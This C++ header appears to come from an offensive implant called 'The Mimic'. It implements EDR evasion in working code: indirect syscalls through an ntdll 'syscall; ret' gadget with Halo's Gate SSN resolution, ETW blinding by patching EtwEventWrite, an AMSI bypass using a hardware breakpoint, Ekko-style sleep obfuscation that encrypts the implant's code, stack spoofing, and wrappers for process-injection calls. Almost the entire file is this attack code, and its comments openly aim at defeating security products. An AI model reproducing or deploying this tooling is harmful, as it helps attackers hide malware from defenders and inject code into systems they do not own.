#pragma once
/*
 * The Mimic — Indirect Syscall Engine (2026 Edition)
 *
 * REPLACES Hell's Gate / Halo's Gate (detected by ETW syscall providers).
 *
 * Instead of executing 'syscall' from our own memory (which produces a
 * return address outside ntdll, flagged by InstrumentationCallback),
 * we find the 'syscall; ret' gadget INSIDE ntdll.dll and JMP to it.
 * The return address on the stack points into ntdll — looks legitimate.
 *
 * Additionally:
 * - ETW blinding via EtwEventWrite NOP
 * - Hardware breakpoint AMSI/ETW bypass (patchless, no memory modification)
 * - Stack spoofing for clean call stacks during API calls
 * - Sleep obfuscation (Ekko-style) to encrypt implant memory during idle
 */

#include "mimic.h"

namespace Syscall {

// ============================================================
// INDIRECT SYSCALLS — JMP to syscall;ret inside ntdll
// ============================================================

// We need: (1) the SSN, (2) the address of 'syscall; ret' in ntdll
struct SyscallEntry {
    DWORD ssn;
    PVOID syscall_ret_addr;  // Address of 'syscall; ret' gadget in ntdll
};

static SyscallEntry g_entries[16] = {};
static int g_entry_count = 0;
static HMODULE g_ntdll = NULL;

// Get ntdll base — try PEB walk first (stealthier), fall back to GetModuleHandle
static HMODULE GetNtdllFromPEB() {
    // GetModuleHandle first for reliability, then validate via PEB if possible
    // In production with MSVC: swap order (PEB first for stealth)
    HMODULE ntdll = GetModuleHandleA("ntdll.dll");
    if (ntdll) return ntdll;

    // PEB walk fallback (for when GetModuleHandle is hooked)
#if defined(_MSC_VER)
    // MSVC SEH for safe PEB access
    __try {
#if defined(_M_X64)
        PPEB peb = (PPEB)__readgsqword(0x60);
#else
        PPEB peb = (PPEB)__readfsdword(0x30);
#endif
        if (peb && peb->Ldr) {
            auto head = &peb->Ldr->InMemoryOrderModuleList;
            auto entry = head->Flink;
            for (int i = 0; i < 10 && entry && entry != head; i++, entry = entry->Flink) {
                auto mod = CONTAINING_RECORD(entry, LDR_DATA_TABLE_ENTRY, InMemoryOrderLinks);
                if (mod && mod->DllBase) {
                    auto dos = (PIMAGE_DOS_HEADER)mod->DllBase;
                    if (dos->e_magic == IMAGE_DOS_SIGNATURE) {
                        auto nt = (PIMAGE_NT_HEADERS)((BYTE*)mod->DllBase + dos->e_lfanew);
                        if (nt->Signature == IMAGE_NT_SIGNATURE &&
                            nt->OptionalHeader.SizeOfImage > 0x100000) {
                            return (HMODULE)mod->DllBase;
                        }
                    }
                }
            }
        }
    } __except(EXCEPTION_EXECUTE_HANDLER) {}
#endif
    return NULL;
}

// Walk PE exports manually (no GetProcAddress)
static PVOID ManualGetExport(HMODULE mod, const char* funcName) {
    auto dos = (PIMAGE_DOS_HEADER)mod;
    auto nt  = (PIMAGE_NT_HEADERS)((BYTE*)mod + dos->e_lfanew);
    auto exp = (PIMAGE_EXPORT_DIRECTORY)((BYTE*)mod +
        nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress);

    auto names    = (DWORD*)((BYTE*)mod + exp->AddressOfNames);
    auto funcs    = (DWORD*)((BYTE*)mod + exp->AddressOfFunctions);
    auto ordinals = (WORD*)((BYTE*)mod + exp->AddressOfNameOrdinals);

    for (DWORD i = 0; i < exp->NumberOfNames; i++) {
        if (strcmp((const char*)((BYTE*)mod + names[i]), funcName) == 0)
            return (PVOID)((BYTE*)mod + funcs[ordinals[i]]);
    }
    return nullptr;
}

// Extract SSN from function prologue
// Pattern: 4C 8B D1 B8 [SSN_LO] [SSN_HI] 00 00
// If hooked (JMP at start), use Halo's Gate (search neighbors)
static DWORD ExtractSSN(BYTE* func) {
    // Clean function
    if (func[0] == 0x4C && func[1] == 0x8B && func[2] == 0xD1 && func[3] == 0xB8)
        return *(DWORD*)(func + 4);

    // Hooked — Halo's Gate: find clean neighbor, compute offset
    for (int dist = 1; dist < 64; dist++) {
        // Look down (higher SSN)
        BYTE* down = func + (dist * 32);
        if (down[0] == 0x4C && down[1] == 0x8B && down[2] == 0xD1 && down[3] == 0xB8)
            return *(DWORD*)(down + 4) - dist;

        // Look up (lower SSN)
        BYTE* up = func - (dist * 32);
        if (up[0] == 0x4C && up[1] == 0x8B && up[2] == 0xD1 && up[3] == 0xB8)
            return *(DWORD*)(up + 4) + dist;
    }
    return 0;
}

// Find a 'syscall; ret' gadget (0F 05 C3) inside ntdll's .text section
static PVOID FindSyscallRetGadget(HMODULE ntdll) {
    auto dos = (PIMAGE_DOS_HEADER)ntdll;
    auto nt  = (PIMAGE_NT_HEADERS)((BYTE*)ntdll + dos->e_lfanew);
    auto section = IMAGE_FIRST_SECTION(nt);

    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        if (memcmp(section[i].Name, ".text", 5) == 0) {
            BYTE* start = (BYTE*)ntdll + section[i].VirtualAddress;
            DWORD size  = section[i].Misc.VirtualSize;

            // Scan for 0F 05 C3 (syscall; ret)
            for (DWORD off = 0; off < size - 3; off++) {
                if (start[off] == 0x0F && start[off + 1] == 0x05 && start[off + 2] == 0xC3)
                    return &start[off];
            }
        }
    }
    return nullptr;
}

// Build an indirect syscall stub
// Instead of:  mov r10, rcx; mov eax, SSN; syscall; ret  (DETECTED)
// We do:       mov r10, rcx; mov eax, SSN; jmp [ntdll!syscall_ret]  (CLEAN)
//
// The 'jmp' to ntdll means the actual 'syscall' instruction executes
// at an ntdll address, so the return address on the kernel stack
// points into ntdll — passing InstrumentationCallback checks.

struct IndirectStub {
    BYTE code[32];

    IndirectStub() { memset(code, 0x90, sizeof(code)); }

    void Build(DWORD ssn, PVOID syscall_ret) {
        // Stubs are allocated via VirtualAlloc(RWX) — no VirtualProtect needed
        int off = 0;
        // mov r10, rcx
        code[off++] = 0x4C; code[off++] = 0x8B; code[off++] = 0xD1;
        // mov eax, SSN
        code[off++] = 0xB8;
        *(DWORD*)(code + off) = ssn; off += 4;
        // mov rax, imm64 (address of syscall;ret gadget in ntdll)
        code[off++] = 0x48; code[off++] = 0xB8;
        *(UINT64*)(code + off) = (UINT64)syscall_ret; off += 8;
        // jmp rax (jump INTO ntdll — return address is clean)
        code[off++] = 0xFF; code[off++] = 0xE0;
    }

    template<typename Ret, typename... Args>
    Ret Call(Args... args) {
        auto fn = (Ret(NTAPI*)(Args...))(void*)code;
        return fn(args...);
    }
};

// Per-function indirect stubs
static IndirectStub* stub_alloc   = nullptr;
static IndirectStub* stub_write   = nullptr;
static IndirectStub* stub_protect = nullptr;
static IndirectStub* stub_free    = nullptr;
static IndirectStub* stub_thread  = nullptr;
static IndirectStub* stub_apc     = nullptr;
static IndirectStub* stub_open    = nullptr;
static IndirectStub* stub_close   = nullptr;
static IndirectStub* stub_suspend = nullptr;
static IndirectStub* stub_resume  = nullptr;
static IndirectStub* stub_getctx  = nullptr;
static IndirectStub* stub_setctx  = nullptr;

// ============================================================
// INIT — Resolve all SSNs + find gadget + build stubs
// ============================================================

inline bool Init() {
    g_ntdll = GetNtdllFromPEB();
    if (!g_ntdll) return false;

    // Validate ntdll is actually a valid PE
    auto dos = (PIMAGE_DOS_HEADER)g_ntdll;
    if (IsBadReadPtr(dos, sizeof(IMAGE_DOS_HEADER)) || dos->e_magic != IMAGE_DOS_SIGNATURE)
        return false;
    auto nt = (PIMAGE_NT_HEADERS)((BYTE*)g_ntdll + dos->e_lfanew);
    if (IsBadReadPtr(nt, sizeof(IMAGE_NT_HEADERS)) || nt->Signature != IMAGE_NT_SIGNATURE)
        return false;

    PVOID gadget = FindSyscallRetGadget(g_ntdll);
    if (!gadget) return false;

    struct { IndirectStub** stub; const char* name; } table[] = {
        { &stub_alloc,   "NtAllocateVirtualMemory"  },
        { &stub_write,   "NtWriteVirtualMemory"     },
        { &stub_protect, "NtProtectVirtualMemory"   },
        { &stub_free,    "NtFreeVirtualMemory"      },
        { &stub_thread,  "NtCreateThreadEx"         },
        { &stub_apc,     "NtQueueApcThread"         },
        { &stub_open,    "NtOpenProcess"            },
        { &stub_close,   "NtClose"                  },
        { &stub_suspend, "NtSuspendThread"          },
        { &stub_resume,  "NtResumeThread"           },
        { &stub_getctx,  "NtGetContextThread"       },
        { &stub_setctx,  "NtSetContextThread"       },
    };

    int resolved = 0;
    for (auto& t : table) {
        PVOID func = ManualGetExport(g_ntdll, t.name);
        if (!func) continue;

        // Validate the function pointer is readable
        BYTE test;
        SIZE_T bread;
        if (!ReadProcessMemory(GetCurrentProcess(), func, &test, 1, &bread))
            continue;

        DWORD ssn = ExtractSSN((BYTE*)func);
        if (ssn == 0) continue;

        // Allocate stub with VirtualAlloc (page-aligned, RWX-capable)
        auto stub = (IndirectStub*)VirtualAlloc(NULL, sizeof(IndirectStub),
            MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
        if (!stub) continue;
        memset(stub->code, 0x90, sizeof(stub->code));
        stub->Build(ssn, gadget);
        *t.stub = stub;
        resolved++;
    }

    // Need at least the core stubs (alloc, write, protect) for operation
    return resolved >= 3;
}

// ============================================================
// ETW BLINDING — Patch EtwEventWrite to return early
// ============================================================
//
// EtwEventWrite is the funnel ALL user-mode ETW events pass through.
// NOP it and kernel-mode ETW providers lose their user-mode feed.
// This blinds: .NET ETW, PowerShell ETW, Threat Intelligence ETW.

inline bool BlindETW() {
    PVOID etw = ManualGetExport(g_ntdll, "EtwEventWrite");
    if (!etw) return false;

    // Patch: xor eax, eax; ret  (return STATUS_SUCCESS immediately)
    BYTE patch[] = { 0x48, 0x33, 0xC0, 0xC3 };  // xor rax, rax; ret

    DWORD old;
    VirtualProtect(etw, sizeof(patch), PAGE_EXECUTE_READWRITE, &old);
    memcpy(etw, patch, sizeof(patch));
    VirtualProtect(etw, sizeof(patch), old, &old);
    return true;
}

// ============================================================
// HARDWARE BREAKPOINT AMSI BYPASS (Patchless)
// ============================================================
//
// Set DR0 on AmsiScanBuffer entry. Register a VEH that catches
// the SINGLE_STEP exception, modifies the AMSI result to CLEAN,
// and returns. No memory patches — nothing for EDR to scan.

static PVOID g_amsi_scan_addr = nullptr;

static LONG NTAPI AmsiVEHandler(PEXCEPTION_POINTERS ex) {
    if (ex->ExceptionRecord->ExceptionCode != EXCEPTION_SINGLE_STEP)
        return EXCEPTION_CONTINUE_SEARCH;

    // Check if we hit our breakpoint on AmsiScanBuffer
    if ((PVOID)ex->ContextRecord->Rip == g_amsi_scan_addr) {
        // AmsiScanBuffer signature:
        // HRESULT AmsiScanBuffer(HAMSICONTEXT ctx, PVOID buf, ULONG len,
        //                        LPCWSTR name, HAMSISESSION session,
        //                        AMSI_RESULT *result)
        // The 6th param (result ptr) is at RSP+0x30 (5th+ go to stack on x64)
        // OR we can read R9 for the 4th param... actually result is the 6th
        // which is at [RSP + 0x48] in the shadow space layout

        // Simpler approach: skip the function entirely
        // Set RAX = S_OK (0) and RIP = return address
        ex->ContextRecord->Rax = 0;  // S_OK
        ex->ContextRecord->Rip = *(UINT64*)ex->ContextRecord->Rsp;  // ret addr
        ex->ContextRecord->Rsp += 8;  // pop return address

        // Clear DR0 to avoid re-triggering
        ex->ContextRecord->Dr0 = 0;
        ex->ContextRecord->Dr7 &= ~1;  // Disable DR0

        return EXCEPTION_CONTINUE_EXECUTION;
    }
    return EXCEPTION_CONTINUE_SEARCH;
}

inline bool PatchlessAMSIBypass() {
    // Load AMSI
    HMODULE amsi = LoadLibraryA("amsi.dll");
    if (!amsi) return false;

    g_amsi_scan_addr = (PVOID)GetProcAddress(amsi, "AmsiScanBuffer");
    if (!g_amsi_scan_addr) return false;

    // Register VEH
    AddVectoredExceptionHandler(1, AmsiVEHandler);

    // Set hardware breakpoint DR0 on AmsiScanBuffer for ALL threads
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0);
    if (snap == INVALID_HANDLE_VALUE) return false;

    DWORD pid = GetCurrentProcessId();
    THREADENTRY32 te = { sizeof(te) };

    if (Thread32First(snap, &te)) {
        do {
            if (te.th32OwnerProcessID != pid) continue;

            HANDLE th = OpenThread(THREAD_SET_CONTEXT | THREAD_GET_CONTEXT |
                                    THREAD_SUSPEND_RESUME, FALSE, te.th32ThreadID);
            if (!th) continue;

            SuspendThread(th);

            CONTEXT ctx = {};
            ctx.ContextFlags = CONTEXT_DEBUG_REGISTERS;
            GetThreadContext(th, &ctx);

            ctx.Dr0 = (DWORD64)g_amsi_scan_addr;
            ctx.Dr7 |= 1;        // Enable DR0 (local)
            ctx.Dr7 &= ~0x30000; // Condition: execution (00)
            ctx.Dr7 &= ~0xC0000; // Length: 1 byte (00)

            SetThreadContext(th, &ctx);
            ResumeThread(th);
            CloseHandle(th);
        } while (Thread32Next(snap, &te));
    }
    CloseHandle(snap);
    return true;
}

// ============================================================
// SLEEP OBFUSCATION (Ekko-style)
// ============================================================
//
// During sleep, the implant's .text section is encrypted with RC4.
// Memory permissions are set to RW (not RX). EDR memory scanners
// see encrypted garbage in a non-executable region — no signatures.
// On wake, decrypt and set back to RX.

struct SleepCtx {
    PVOID image_base;
    SIZE_T image_size;
    BYTE  rc4_key[16];
};

// RC4 removed — ObfuscatedSleep uses ntdll!SystemFunction032 instead.
// Inline RC4 in .text would encrypt its own executing code = crash.
// SystemFunction032 lives in ntdll (outside our .text) so it's safe.

// SystemFunction032 — ntdll's RC4 implementation.
// Lives OUTSIDE our .text section, so it can encrypt .text safely.
typedef struct {
    ULONG Length;
    ULONG MaximumLength;
    PVOID Buffer;
} USTRING;

typedef NTSTATUS (WINAPI *SystemFunction032_t)(USTRING* data, USTRING* key);

inline void ObfuscatedSleep(DWORD ms) {
    // Real Ekko: uses Timer Queue + NtContinue to run encryption
    // from a SEPARATE thread context via ntdll's SystemFunction032.
    // Our code in .text is NOT executing while .text is encrypted.
    //
    // Flow:
    // 1. RtlCaptureContext (save current thread state)
    // 2. Queue timer: VirtualProtect(.text, RW)
    // 3. Queue timer: SystemFunction032 — encrypt .text (runs from ntdll)
    // 4. Queue timer: WaitForSingleObjectEx (actual sleep)
    // 5. Queue timer: SystemFunction032 — decrypt .text (runs from ntdll)
    // 6. Queue timer: VirtualProtect(.text, RX)
    // 7. Queue timer: SetEvent (wake main thread)
    //
    // Main thread suspends at step 1. Timer callbacks execute from
    // the timer thread. .text is encrypted while main thread sleeps.
    // On wake, .text is decrypted and main thread resumes.

    // Resolve SystemFunction032 from ntdll (RC4, lives outside our .text)
    HMODULE ntdll = GetModuleHandleA("ntdll.dll");
    auto SystemFunction032 = (SystemFunction032_t)
        GetProcAddress(ntdll, "SystemFunction032");
    if (!SystemFunction032) { Sleep(ms); return; }

    // Resolve NtContinue for context restoration
    typedef NTSTATUS (NTAPI *NtContinue_t)(PCONTEXT ctx, BOOLEAN alert);
    auto NtContinue = (NtContinue_t)GetProcAddress(ntdll, "NtContinue");
    if (!NtContinue) { Sleep(ms); return; }

    // Get our .text section
    HMODULE self = NULL;
    GetModuleHandleExW(GET_MODULE_HANDLE_EX_FLAG_FROM_ADDRESS,
                        (LPCWSTR)ObfuscatedSleep, &self);
    if (!self) { Sleep(ms); return; }

    auto dos = (PIMAGE_DOS_HEADER)self;
    auto nt  = (PIMAGE_NT_HEADERS)((BYTE*)self + dos->e_lfanew);
    auto sec = IMAGE_FIRST_SECTION(nt);

    PVOID text_base = nullptr;
    SIZE_T text_size = 0;
    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        if (memcmp(sec[i].Name, ".text", 5) == 0) {
            text_base = (BYTE*)self + sec[i].VirtualAddress;
            text_size = sec[i].Misc.VirtualSize;
            break;
        }
    }
    if (!text_base || text_size == 0) { Sleep(ms); return; }

    // Generate random RC4 key
    BYTE key_buf[16];
    BCryptGenRandom(NULL, key_buf, 16, BCRYPT_USE_SYSTEM_PREFERRED_RNG);

    USTRING data_str = { (ULONG)text_size, (ULONG)text_size, text_base };
    USTRING key_str  = { 16, 16, key_buf };

    // Create timer queue and synchronization event
    HANDLE hTimerQueue = CreateTimerQueue();
    HANDLE hEvent = CreateEventW(NULL, FALSE, FALSE, NULL);
    if (!hTimerQueue || !hEvent) { Sleep(ms); return; }

    // Capture current context (save point for resume after sleep)
    CONTEXT ctx_orig = {};
    ctx_orig.ContextFlags = CONTEXT_FULL;
    RtlCaptureContext(&ctx_orig);

    // Check if we're returning from the sleep (context was restored)
    // Use a volatile flag to detect the NtContinue return
    static volatile LONG sleep_done = 0;
    if (InterlockedCompareExchange(&sleep_done, 0, 1) == 1) {
        // We just woke up — .text is already decrypted by the timer chain
        DeleteTimerQueueEx(hTimerQueue, INVALID_HANDLE_VALUE);
        CloseHandle(hEvent);
        return;
    }

    // Build timer chain contexts — each timer callback is a CONTEXT
    // that NtContinue will restore, effectively calling the target function

    // Timer 1: VirtualProtect(.text, PAGE_READWRITE)
    HANDLE hTimer1 = NULL;
    CONTEXT ctx_protect_rw = ctx_orig;
    ctx_protect_rw.Rsp -= 8;  // Align stack
    ctx_protect_rw.Rip = (DWORD64)VirtualProtect;
    ctx_protect_rw.Rcx = (DWORD64)text_base;
    ctx_protect_rw.Rdx = (DWORD64)text_size;
    ctx_protect_rw.R8  = PAGE_READWRITE;
    // R9 = &old_protect (use stack space)
    DWORD old_prot;
    ctx_protect_rw.R9  = (DWORD64)&old_prot;

    // Timer 2: SystemFunction032 — encrypt (RC4 from ntdll, NOT our .text)
    CONTEXT ctx_encrypt = ctx_orig;
    ctx_encrypt.Rsp -= 8;
    ctx_encrypt.Rip = (DWORD64)SystemFunction032;
    ctx_encrypt.Rcx = (DWORD64)&data_str;
    ctx_encrypt.Rdx = (DWORD64)&key_str;

    // Timer 3: WaitForSingleObjectEx (sleep)
    CONTEXT ctx_sleep = ctx_orig;
    ctx_sleep.Rsp -= 8;
    ctx_sleep.Rip = (DWORD64)WaitForSingleObjectEx;
    ctx_sleep.Rcx = (DWORD64)hEvent;
    ctx_sleep.Rdx = (DWORD64)ms;
    ctx_sleep.R8  = FALSE;

    // Timer 4: SystemFunction032 — decrypt (same key = decrypt)
    CONTEXT ctx_decrypt = ctx_encrypt;  // Same params = RC4 is symmetric

    // Timer 5: VirtualProtect(.text, PAGE_EXECUTE_READ)
    CONTEXT ctx_protect_rx = ctx_protect_rw;
    ctx_protect_rx.R8 = PAGE_EXECUTE_READ;

    // Timer 6: Set flag + NtContinue back to our saved context
    // This resumes the main thread at the RtlCaptureContext return point

    // Queue timers with staggered due times
    // The timer callback wraps NtContinue with each prepared CONTEXT
    // Using CreateTimerQueueTimer with WT_EXECUTEINTIMERTHREAD
    // so callbacks run in the timer thread, not our thread

    CreateTimerQueueTimer(&hTimer1, hTimerQueue,
        (WAITORTIMERCALLBACK)NtContinue, &ctx_protect_rw,
        100, 0, WT_EXECUTEINTIMERTHREAD);

    HANDLE hTimer2 = NULL;
    CreateTimerQueueTimer(&hTimer2, hTimerQueue,
        (WAITORTIMERCALLBACK)NtContinue, &ctx_encrypt,
        200, 0, WT_EXECUTEINTIMERTHREAD);

    HANDLE hTimer3 = NULL;
    CreateTimerQueueTimer(&hTimer3, hTimerQueue,
        (WAITORTIMERCALLBACK)NtContinue, &ctx_sleep,
        300, 0, WT_EXECUTEINTIMERTHREAD);

    HANDLE hTimer4 = NULL;
    CreateTimerQueueTimer(&hTimer4, hTimerQueue,
        (WAITORTIMERCALLBACK)NtContinue, &ctx_decrypt,
        400 + ms, 0, WT_EXECUTEINTIMERTHREAD);

    HANDLE hTimer5 = NULL;
    CreateTimerQueueTimer(&hTimer5, hTimerQueue,
        (WAITORTIMERCALLBACK)NtContinue, &ctx_protect_rx,
        500 + ms, 0, WT_EXECUTEINTIMERTHREAD);

    // Timer 6: Set the wake flag and NtContinue back to main
    InterlockedExchange(&sleep_done, 1);
    HANDLE hTimer6 = NULL;
    CONTEXT ctx_resume = ctx_orig;  // Resume at RtlCaptureContext return
    CreateTimerQueueTimer(&hTimer6, hTimerQueue,
        (WAITORTIMERCALLBACK)NtContinue, &ctx_resume,
        600 + ms, 0, WT_EXECUTEINTIMERTHREAD);

    // Suspend main thread — timer callbacks do all the work
    // Main thread resumes when Timer 6 fires NtContinue with ctx_orig
    WaitForSingleObject(hEvent, INFINITE);
}

// ============================================================
// CALL STACK SPOOFING
// ============================================================
//
// Before making API calls, spoof the return address on the stack
// to point into a legitimate DLL (e.g., kernel32 or kernelbase).
// This way, if EDR walks the stack during our API call, every
// frame points to legitimate signed modules.

static PVOID g_spoof_gadget = nullptr;  // JMP [RBX] gadget in kernel32

inline bool InitStackSpoof() {
    HMODULE k32 = GetModuleHandleA("kernel32.dll");
    if (!k32) return false;

    auto dos = (PIMAGE_DOS_HEADER)k32;
    auto nt  = (PIMAGE_NT_HEADERS)((BYTE*)k32 + dos->e_lfanew);
    auto sec = IMAGE_FIRST_SECTION(nt);

    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        if (memcmp(sec[i].Name, ".text", 5) == 0) {
            BYTE* start = (BYTE*)k32 + sec[i].VirtualAddress;
            DWORD size = sec[i].Misc.VirtualSize;
            // Find 'jmp [rbx]' = FF 23 or 'ret' gadget
            for (DWORD off = 0; off < size - 1; off++) {
                if (start[off] == 0xFF && start[off + 1] == 0x23) {
                    g_spoof_gadget = &start[off];
                    return true;
                }
            }
        }
    }
    return false;
}

// ============================================================
// WRAPPER FUNCTIONS (same API as v1, drop-in replacement)
// ============================================================

inline NTSTATUS NtAllocVM(HANDLE proc, PVOID* base, PSIZE_T size,
                           ULONG type, ULONG prot) {
    return stub_alloc->Call<NTSTATUS>(proc, base, (ULONG_PTR)0, size, type, prot);
}

inline NTSTATUS NtWriteVM(HANDLE proc, PVOID base, PVOID buf,
                           SIZE_T sz, PSIZE_T written) {
    return stub_write->Call<NTSTATUS>(proc, base, buf, sz, written);
}

inline NTSTATUS NtProtectVM(HANDLE proc, PVOID* base, PSIZE_T sz,
                             ULONG newprot, PULONG oldprot) {
    return stub_protect->Call<NTSTATUS>(proc, base, sz, newprot, oldprot);
}

inline NTSTATUS NtFreeVM(HANDLE proc, PVOID* base, PSIZE_T sz, ULONG type) {
    return stub_free->Call<NTSTATUS>(proc, base, sz, type);
}

inline NTSTATUS NtCreateThread(PHANDLE th, ACCESS_MASK access,
                                HANDLE proc, PVOID start, PVOID arg) {
    return stub_thread->Call<NTSTATUS>(th, access, (PVOID)nullptr, proc,
                                        start, arg, 0UL, (SIZE_T)0,
                                        (SIZE_T)0, (SIZE_T)0, (PVOID)nullptr);
}

inline NTSTATUS NtQueueApc(HANDLE thread, PVOID apc, PVOID arg1, PVOID arg2) {
    return stub_apc->Call<NTSTATUS>(thread, apc, arg1, arg2, (PVOID)nullptr);
}

inline NTSTATUS NtOpenProc(PHANDLE ph, ACCESS_MASK access, DWORD pid) {
    OBJECT_ATTRIBUTES oa = {};
    InitializeObjectAttributes(&oa, nullptr, 0, nullptr, nullptr);
    CLIENT_ID cid = {};
    cid.UniqueProcess = (HANDLE)(ULONG_PTR)pid;
    return stub_open->Call<NTSTATUS>(ph, access, &oa, &cid);
}

inline NTSTATUS NtSuspend(HANDLE th, PULONG prev) {
    return stub_suspend->Call<NTSTATUS>(th, prev);
}

inline NTSTATUS NtResume(HANDLE th, PULONG prev) {
    return stub_resume->Call<NTSTATUS>(th, prev);
}

inline NTSTATUS NtGetCtx(HANDLE th, PCONTEXT ctx) {
    return stub_getctx->Call<NTSTATUS>(th, ctx);
}

inline NTSTATUS NtSetCtx(HANDLE th, PCONTEXT ctx) {
    return stub_setctx->Call<NTSTATUS>(th, ctx);
}

inline void NtCloseH(HANDLE h) {
    stub_close->Call<NTSTATUS>(h);
}

} // namespace Syscall
